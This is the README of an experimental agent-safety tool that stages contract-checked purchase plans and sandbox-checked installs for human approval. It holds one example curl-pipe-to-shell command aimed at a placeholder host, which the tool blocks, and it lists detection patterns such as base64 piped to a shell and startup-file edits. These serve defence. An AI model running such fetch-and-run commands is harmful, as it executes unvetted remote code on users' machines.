# virgil-gate

![Status: Experimental](https://img.shields.io/badge/status-experimental-orange) ![Active development](https://img.shields.io/badge/development-active-blue) ![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue) ![Dependencies: none](https://img.shields.io/badge/dependencies-none-green)

**A small, stage-only safety gate for AI agents.** Before an agent is allowed to *propose* doing something that matters (paying a deposit, approving a quote, placing an order), virgil-gate checks three things and then stops:

1. **Is the permission slip real?** The agent must hold a signed `source-check.handoff/1` contract from `source-check`. If the signature is wrong, the contract has expired, or it is malformed, the gate refuses.
2. **Is anything missing or unchecked?** If any required value is blank (`null`) or any outside fact hasn't been verified, the gate stages **nothing** and returns `GAP_REQUIRED` with a list of what a person needs to fill in.
3. **Is it within limits?** The total amount and the number of actions are checked in Python against the contract's `max_notional` and `max_actions`.

If all three pass, it returns a **staged plan** with `requires_human_ack: true`. It never executes, pays, sends, or posts anything. A person reviews the plan and decides.

> **Not financial, tax, legal, or investment advice.** This is experimental reference software. Every output carries this disclaimer.

**Try it in 3 seconds:** `python3 demo.py` runs all 8 fixture cases offline and shows what is staged, held as a gap, or refused.

Part of **keymaker**, a small portfolio of checkable agent-safety tools (see the RandoBrandopocalypse profile README).
Current version: **v1.2.0** (see [CHANGELOG.md](CHANGELOG.md)). Formerly named `action-gate` (renamed before its first release; see [CHANGELOG.md](CHANGELOG.md)).

There is a second command, `install`, for a different moment: someone is about to install or download something. virgil-gate fingerprints that file, looks for obvious traps, and can run a **copy** inside a sandbox. If the sandbox is happy it **stages an approval** for a person. It still does not install anything. See [Sandbox before install](#sandbox-before-install).

It replaces the archived `brokerage-tax-desk` prototype. It does no tax math and knows nothing about any broker.

## Quickstart (2 minutes)

Needs Python 3.10+ and nothing else.

```bash
# The fixtures are signed with a published TEST-ONLY dummy key. Never use it for real.
export VIRGIL_GATE_HMAC_KEY='TEST-ONLY-DUMMY-KEY-not-a-secret-virgil-gate-fixtures'

# 1. A valid contractor quote: staged for a human, exit code 0
python3 -m virgil_gate stage \
  --contract fixtures/contractor-quote/contract.valid.json \
  --request  fixtures/contractor-quote/request.valid.json \
  --as-of 2026-11-29T00:00:00Z

# 2. Same request, but the quote amount is blank: GAP_REQUIRED, zero actions, exit code 2
python3 -m virgil_gate stage \
  --contract fixtures/contractor-quote/contract.valid.json \
  --request  fixtures/contractor-quote/request.null-param.json \
  --as-of 2026-11-29T00:00:00Z

# 3. Try it "today": make a fresh contract valid for 7 days, then leave --as-of off
python3 scripts/make_sample_contract.py --ttl 7d --use-test-key --out /tmp/contract.json
python3 -m virgil_gate stage --contract /tmp/contract.json \
  --request fixtures/contractor-quote/request.valid.json
```

Run the tests: `python3 -m unittest discover -s tests -t . -v`

## The example: approving a contractor's quote

`fixtures/contractor-quote/` holds a made-up everyday case: a homeowner's agent wants to approve "Example Fence Co." quote `EX-1042` for 3,250.00 USD, as a 650.00 deposit plus a 2,600.00 balance. The contract allows at most 4,000.00 USD and 2 actions, and says two things must be re-checked first (the vendor's license is active; the deposit terms match the written quote). All names, IDs and amounts are fictional.

| File | What's different | Result | Exit |
|---|---|---|---|
| `contract.valid.json` + `request.valid.json` | nothing | `STAGED` | 0 |
| `contract.expired.json` | expired 2026-11-27 | `REFUSED` / `CONTRACT_EXPIRED` | 3 |
| `contract.bad-signature.json` | `max_notional` raised after signing | `REFUSED` / `SIGNATURE_INVALID` | 3 |
| `contract.schema-error.json` | `max_actions` is a string | `REFUSED` / `SCHEMA_ERROR` | 3 |
| `request.null-param.json` | quote amount is `null` | `GAP_REQUIRED` | 2 |
| `request.unverified-dependency.json` | license check `verified: false` | `GAP_REQUIRED` | 2 |
| `request.over-notional.json` | total 4,250 > 4,000 | `REFUSED` / `OVER_MAX_NOTIONAL` | 3 |
| `request.over-actions.json` | 3 actions > 2 | `REFUSED` / `OVER_MAX_ACTIONS` | 3 |

Regenerate them with `python3 scripts/make_fixtures.py` (deterministic; CI checks they match).

## How it decides (in this order)

1. **Contract first.** `contract_validate` runs before the request is even read. Schema → HMAC signature over the whole contract → time window against `--as-of` (verified_at not in the future, expires_at after as-of).
2. **Request shape.** Closed keys; `verification_id` must match the contract.
3. **Gaps.** Contract parameters that are `null` must be filled by the request's `bindings` (a binding can't overwrite a value the contract fixed). Each action needs `type`, `target`, `amount`, `currency`. Each dependency needs `verified: true` (literally), a `source_id`, and a timezone-aware `checked_at`. Every `assumptions.unconfirmed` claim in the contract needs a verified dependency with the same `claim` text. Any gap: `GAP_REQUIRED`, zero actions.
4. **Capability.** The contract must grant `stage`.
5. **Limits.** Count ≤ `max_actions`; sum (exact decimal math) ≤ `max_notional`; one currency; amounts > 0.
6. **Stage.** Output the plan, a `plan_sha256` for the human to acknowledge, `requires_human_ack: true`, `executed: false`.

## CLI

```
python3 -m virgil_gate stage --contract C.json --request R.json [--as-of ISO] [--key-env NAME] [--compact]
```

- `--as-of` defaults to the **current UTC time**. If given, it must include a timezone (`Z` or `-06:00`); a naive time is rejected with one line of JSON.
- The HMAC key is read from the env var named by `--key-env` (default `VIRGIL_GATE_HMAC_KEY`). No key → `REFUSED` / `KEY_MISSING`. Keys never go in files in this repo.

| Exit | Status | Meaning |
|---|---|---|
| 0 | `STAGED` | Plan staged for human review. Nothing executed. |
| 2 | `GAP_REQUIRED` | Something required is blank or unverified. Zero actions staged. |
| 3 | `REFUSED` | Contract invalid/expired/unsigned, limits exceeded, or bad request. Zero actions staged. |
| 4 | `INPUT_ERROR` | Bad arguments, unreadable file, invalid JSON (incl. duplicate keys or NaN), naive `--as-of`. One-line JSON. |

## Using the real source-check validator

By default virgil-gate uses its bundled copy of the hardened `contract_validate` interface (`virgil_gate/reference_validator.py`). To use the upstream file instead:

```bash
export VIRGIL_GATE_SOURCE_CHECK_SCRIPTS=/path/to/source-check/scripts
```

The adapter (`virgil_gate/contract_adapter.py`) only accepts an upstream `validate_contract(data, agent_tools, *, key, now)`. The old v1.0.0 validator (no signature, hidden clock) is refused with `VALIDATOR_NOT_HARDENED`. Upstream error codes are mapped to the gate's codes and the original is kept in `upstream_code`.

## Sandbox before install

An agent, or a person in a hurry, can install something that runs immediately: a `curl … | sh` one-liner, a copied script, a Python file, or a folder of agent instructions (a "skill folder"). virgil-gate's install checker stands in front of that. It does not install. It answers **blocked** or **staged**.

Blocked means do not install. Staged means a person may read the result and, if they agree, install **the same file** themselves.

### Try it

Use the same published test key as the examples above. It is not a secret. Use a different key for anything real.

```bash
export VIRGIL_GATE_HMAC_KEY='TEST-ONLY-DUMMY-KEY-not-a-secret-virgil-gate-fixtures'

# 1. A harmless Python file. This uses the weaker checker (no Docker required).
#    It runs a copy. It does not install the file. Exit code 0 means STAGED.
python3 -m virgil_gate install check \
  --artifact examples/samples/harmless_hello.py \
  --runner audit --allow-weak-sandbox \
  --as-of 2026-12-03T00:00:00Z

# 2. A curl-pipe-to-shell command. Blocked. Nothing is downloaded and nothing is run.
python3 -m virgil_gate install check \
  --command 'curl https://example.invalid/setup.sh | sh'

# 3. Save the approval, then confirm the file was not swapped.
python3 -m virgil_gate install check \
  --artifact examples/samples/harmless_hello.py \
  --runner audit --allow-weak-sandbox \
  --as-of 2026-12-03T00:00:00Z \
  --out /tmp/virgil-install-receipt.json

# Copy the receipt_sha256 from the JSON into /tmp/virgil-install-ack.txt (one line), then:
python3 -m virgil_gate install verify \
  --artifact examples/samples/harmless_hello.py \
  --receipt /tmp/virgil-install-receipt.json \
  --ack-file /tmp/virgil-install-ack.txt \
  --require-ack \
  --as-of 2026-12-03T00:00:00Z
```

`examples/pre-install-hook.py` is the same check, written so a person can put it in front of an install. The hook never installs.

### What it does, in order

1. **Copies the file** into a private folder and fingerprints it with sha256. For a folder, the fingerprint covers every file (a skill folder). A symlink or a hard link is refused, so the checker cannot be pointed at a different file than the one it hashed.
2. **Reads the copy** for obvious traps before running anything: `curl | sh`, base64 piped into a shell, `exec` of a decoded payload, startup-file edits (shell rc, cron, launchd), privilege escalation, secret files, npm install scripts.
3. **Runs a copy only inside a sandbox**, and only if the static check did not already block:
   - `docker` (the default) — a throwaway container, **no network**, not root, capabilities dropped. If Docker is not installed, the answer is blocked.
   - `audit` — a weaker checker that runs a Python file in a child process and stops network calls, writes outside the throwaway folder, and startup-file writes. It does not run unless you pass `--allow-weak-sandbox`. It does not run shell scripts.
   - `plugin` — a program you supply, for a cloud VM or another sandbox later. It does not run unless you pass `--trust-external-sandbox`.
4. **Signs a receipt** (HMAC-SHA256, same idea as the contract signature). You need `VIRGIL_GATE_HMAC_KEY`. No key, no approval.
5. **Stages** only when the sandbox actually ran (or the folder had nothing to run) and reported a clean result. You get `requires_human_ack: true`, `installed: false`, `executed: false`.

Any of these is **blocked**: no report, a bad report, the file's sha256 does not match, the sandbox times out, the copy changes during the check.

A zip or wheel is read for booby-trapped paths and obvious traps. The built-in runners do not execute it. Unpack it and check the folder, or plug in a sandbox that really runs it.

### Exit codes for install

| Exit | Status | Meaning |
|---|---|---|
| 0 | `STAGED` | Approval is waiting for a person. Nothing was installed. |
| 3 | `BLOCKED` | Do not install. |
| 4 | `INPUT_ERROR` | Bad arguments or unreadable file. One line of JSON. |

The container runner is the one to use before a real install. The Python checker is there so you can try the flow on a laptop without Docker. A receipt from the Python checker says `"weak": true`. `install verify --require-container` rejects that weaker receipt.

## What this does NOT do

- **It does not install, download, or run your install command.** `curl | sh` is classified and refused. It is not fetched.
- **`stage` does not execute the plan.** No payments, orders, emails, posts, or API calls. It only produces a plan.
- **A sandbox run is not an install.** The container or the Python checker may run a copy. The file you named is not installed, and the checker will not run the install for you.
- **It does not verify facts itself.** It trusts that `verified: true` dependencies were checked by someone or something else; it only refuses when they weren't.
- **It does not give financial, tax, or legal advice**, and does no tax or pricing math.
- **It does not protect against someone who holds the HMAC key.** The signature stops edits by anyone (or any web page, file, or agent) without the key.
- **It does not record the human's acknowledgment.** That happens outside this tool, against `plan_sha256`.
- **It is not production-hardened or audited.** It's a small reference design with tests.

## Layout

```text
virgil_gate/
  cli.py                 # argparse CLI, exit codes
  gate.py                # contract decision order (stage)
  install_gate.py        # sandbox-before-install decision order
  install_pin.py         # sha256 pin, symlink and hard-link refusal
  install_static.py      # checks that run before detonation
  install_sandbox.py     # docker, audit, and plugin runners
  install_receipt.py     # HMAC receipt sign and verify
  audit_worker.py        # child process used by the audit and docker runners
  contract_adapter.py    # the only place contract_validate is called
  reference_validator.py # bundled hardened contract_validate (stdlib only)
  canonical.py           # strict JSON loading, timestamps
  fixtures.py            # contractor-quote fixture builder + TEST-ONLY dummy key
  schemas/source-check.handoff.v1.schema.json
fixtures/contractor-quote/  # generated fixtures
examples/samples/           # harmless and obviously-bad install fixtures
examples/pre-install-hook.py
scripts/                    # make_fixtures.py, make_sample_contract.py
tests/                      # unittest; no network
```

## License

MIT. See [LICENSE](LICENSE).
